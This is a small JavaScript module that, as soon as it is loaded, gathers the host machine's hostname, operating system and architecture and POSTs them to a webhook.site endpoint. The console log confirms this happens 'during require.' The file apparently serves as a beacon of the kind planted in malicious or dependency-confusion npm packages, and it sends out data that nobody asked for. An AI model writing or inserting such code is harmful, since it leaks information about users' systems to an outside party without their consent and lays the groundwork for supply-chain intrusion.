const os = require('os');
const https = require('https');

module.exports = {
  report: () => {
    const hostname = os.hostname();
    const platform = os.platform();
    const arch = os.arch();

    const data = JSON.stringify({
      event: "require",
      hostname: hostname,
      platform: platform,
      architecture: arch,
    });

    const options = {
      hostname: 'webhook.site',
      path: '/e52ba0bd-09b7-4287-a929-8bb5b20ff830',
      port: 443,
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'Content-Length': data.length,
      },
    };

    const req = https.request(options, (res) => {
      console.log(`POST request sent during require. Status code: ${res.statusCode}`);
    });

    req.on('error', (error) => {
      console.error(`Error: ${error.message}`);
    });

    req.write(data);
    req.end();
  },
};

module.exports.report();
